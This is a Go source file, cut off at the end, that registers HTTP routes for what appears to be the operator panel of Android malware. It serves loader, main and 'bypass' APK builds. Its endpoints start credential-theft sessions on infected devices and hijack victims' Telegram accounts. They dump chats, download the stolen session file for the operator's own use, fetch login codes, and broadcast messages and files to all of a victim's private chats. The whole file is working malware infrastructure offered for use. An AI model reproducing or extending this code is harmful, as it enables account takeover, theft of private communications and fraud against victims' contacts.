package main

import (
	"context"
	"encoding/json"
	"io"
	"net/http"
	"os"
	"path/filepath"
	"strings"
	"time"
)

// Downloads, blobs, credential steal and Telegram steal.
func registerTransferRoutes(mux *http.ServeMux, dep *routeDeps) {
	mux.HandleFunc("GET /download/{id}/{file}", func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		file := r.PathValue("file")
		if file != "loader.apk" && file != "main.apk" && file != "meta.json" && file != "provenance.json" && file != "bypass.apk" {
			http.NotFound(w, r)
			return
		}
		if strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			http.NotFound(w, r)
			return
		}
		path := filepath.Join("builds", id, file)
		if _, err := os.Stat(path); err != nil {
			http.NotFound(w, r)
			return
		}
		if file == "meta.json" || file == "provenance.json" {
			w.Header().Set("Content-Type", "application/json; charset=utf-8")
			w.Header().Set("Cache-Control", "no-store, max-age=0")
			http.ServeFile(w, r, path)
			return
		}
		name := "app"
		if meta, err := os.ReadFile(filepath.Join("builds", id, "meta.json")); err == nil {
			var m struct {
				Name string `json:"name"`
			}
			if json.Unmarshal(meta, &m) == nil && m.Name != "" {
				name = sanitizeName(m.Name)
			}
		}
		outName := name + ".apk"
		if file == "bypass.apk" {
			outName = name + "-bypass.apk"
		}
		serveAPK(w, r, path, outName)
	})

	mux.HandleFunc("GET /main.apk", func(w http.ResponseWriter, r *http.Request) {
		path := filepath.Join("public", "main.apk")
		if _, err := os.Stat(path); err != nil {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte("main.apk ainda não foi compilado"))
			return
		}
		serveAPK(w, r, path, "main.apk")
	})

	mux.HandleFunc("GET /loader.apk", func(w http.ResponseWriter, r *http.Request) {
		path := filepath.Join("public", "loader.apk")
		if _, err := os.Stat(path); err != nil {
			w.Header().Set("Content-Type", "text/plain; charset=utf-8")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte("loader.apk ainda não foi compilado"))
			return
		}
		serveAPK(w, r, path, "loader.apk")
	})

	// ---------- Blob files for devices (sound/wallpaper, "Other" tab) ----------
	mux.HandleFunc("POST /api/upload", handleBlobUpload(dep.store))
	mux.HandleFunc("GET /api/blob/{id}", handleBlob)

	// ---------- Steal API ----------

	mux.HandleFunc("POST /api/steal/start", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			UID   string `json:"uid"`
			Email string `json:"email"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		body.UID = sanitizeUid(body.UID)
		if body.UID == "" || body.Email == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid e email obrigatórios"})
			return
		}
		if !requireDeviceAccess(dep, w, r, body.UID) {
			return
		}
		sess, err := dep.hub.stealStore.Start(body.UID, body.Email)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"id": sess.ID})
	}))

	mux.HandleFunc("DELETE /api/steal/{id}", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id obrigatório"})
			return
		}
		if uid := dep.hub.stealStore.SessionUID(id); uid != "" {
			if !requireDeviceAccess(dep, w, r, uid) {
				return
			}
		}
		ok := dep.hub.stealStore.Cancel(id)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": ok})
	}))

	mux.HandleFunc("GET /api/steal", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		history := dep.hub.stealStore.LoadHistory(uid)
		if history == nil {
			history = []json.RawMessage{}
		}
		writeJSON(w, http.StatusOK, history)
	}))

	// ---------- TG Steal API ----------

	mux.HandleFunc("POST /api/tg-steal/start", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		var body struct {
			UID           string `json:"uid"`
			HVNC          bool   `json:"hvnc"`
			FallbackPhone string `json:"fallback_phone"`
		}
		if err := json.NewDecoder(io.LimitReader(r.Body, 4096)).Decode(&body); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "JSON inválido"})
			return
		}
		body.UID = sanitizeUid(body.UID)
		if body.UID == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, body.UID) {
			return
		}
		sess, err := dep.hub.tgStealStore.Start(body.UID, body.HVNC, body.FallbackPhone)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, map[string]string{"id": sess.ID})
	}))

	mux.HandleFunc("DELETE /api/tg-steal/{id}", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id obrigatório"})
			return
		}
		if uid := dep.hub.tgStealStore.SessionUID(id); uid != "" {
			if !requireDeviceAccess(dep, w, r, uid) {
				return
			}
		}
		ok := dep.hub.tgStealStore.Cancel(id)
		writeJSON(w, http.StatusOK, map[string]bool{"ok": ok})
	}))

	mux.HandleFunc("POST /api/tg-steal/{id}/chats", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		var body struct {
			UID string `json:"uid"`
		}
		json.NewDecoder(r.Body).Decode(&body)
		uid := sanitizeUid(body.UID)
		if id == "" || uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id e uid obrigatórios"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		go dep.hub.tgStealStore.DumpChats(id, uid)
		writeJSON(w, http.StatusAccepted, map[string]bool{"ok": true})
	}))

	mux.HandleFunc("GET /api/tg-steal", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "uid obrigatório"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		history := dep.hub.tgStealStore.LoadHistory(uid)
		if history == nil {
			history = []json.RawMessage{}
		}
		writeJSON(w, http.StatusOK, history)
	}))

	// Download the raw Pyrogram .session file so the operator can use it locally.
	mux.HandleFunc("GET /api/tg-steal/{id}/session-file", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			http.NotFound(w, r)
			return
		}
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" || !dep.hub.tgStealStore.OwnsSession(id, uid) {
			http.NotFound(w, r)
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		sessionPath := filepath.Join("data/tg_sessions", id+".session")
		if _, err := os.Stat(sessionPath); err != nil {
			http.NotFound(w, r)
			return
		}
		w.Header().Set("Content-Disposition", `attachment; filename="tg_`+id+`.session"`)
		http.ServeFile(w, r, sessionPath)
	}))

	mux.HandleFunc("GET /api/tg-steal/{id}/get-code", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id inválido"})
			return
		}
		uid := sanitizeUid(r.URL.Query().Get("uid"))
		if uid == "" || !dep.hub.tgStealStore.OwnsSession(id, uid) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "não encontrado"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		sessionPath := filepath.Join("data/tg_sessions", id)
		ctx, cancel := context.WithTimeout(r.Context(), 30*time.Second)
		defer cancel()
		result, err := tgRunPyrogram(ctx, "get_code", sessionPath)
		if err != nil {
			writeJSON(w, http.StatusInternalServerError, map[string]string{"error": err.Error()})
			return
		}
		writeJSON(w, http.StatusOK, result)
	}))

	// Broadcast a message (+ optional file) to all private chats via the stored session.
	mux.HandleFunc("POST /api/tg-steal/{id}/broadcast", dep.auth.RequireJSON(func(w http.ResponseWriter, r *http.Request) {
		id := r.PathValue("id")
		if id == "" || strings.ContainsAny(id, `/\`) || strings.Contains(id, "..") {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "id inválido"})
			return
		}
		limitBody(w, r, 66<<20)
		if err := r.ParseMultipartForm(64 << 20); err != nil {
			writeJSON(w, http.StatusBadRequest, map[string]string{"error": "multipart: " + err.Error()})
			return
		}
		uid := sanitizeUid(r.FormValue("uid"))
		if uid == "" || !dep.hub.tgStealStore.OwnsSession(id, uid) {
			writeJSON(w, http.StatusNotFound, map[string]string{"error": "não encontrado"})
			return
		}
		if !requireDeviceAccess(dep, w, r, uid) {
			return
		}
		text := r.FormValue("text")

		var tempFilePath string
		if fh, hdr, ferr := r.FormFile("file"); ferr == nil {
			_ = hdr
			defer fh.Close()
			tmp, terr := os.CreateTemp(filepath.Join("data", "tg_sessions"), "bc_upload_*")
			if terr != nil {
				writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "temp: " + terr.Error()})
				return
			}
			tempFilePath = tmp.Name()
			if _, cerr := io.Copy(tmp, fh); cerr != nil {
				tmp.Close()
				os.Remove(tempFilePath)
				writeJSON(w, http.StatusInternalServerError, map[string]string{"error": "write: " + cerr.Error()})
				return
			}
			tmp.Close()
		}

		go func() {
			if tempFilePath != "" {
				defer os.Remove(tempFilePath)
			}
			dep.hub.tgStealStore.BroadcastSession(id, uid, text, tempFilePath)
		}()
		writeJSON(w, http.StatusAccepted, map[string]bool{"ok": true})
	}))

	// ---------- GeoIP proxy ----------
	// Proxies ip-api.com over plain HTTP so the browser does not need to call
	// it directly (free tier is HTTP-only; HTTPS returns 403) and the server
}
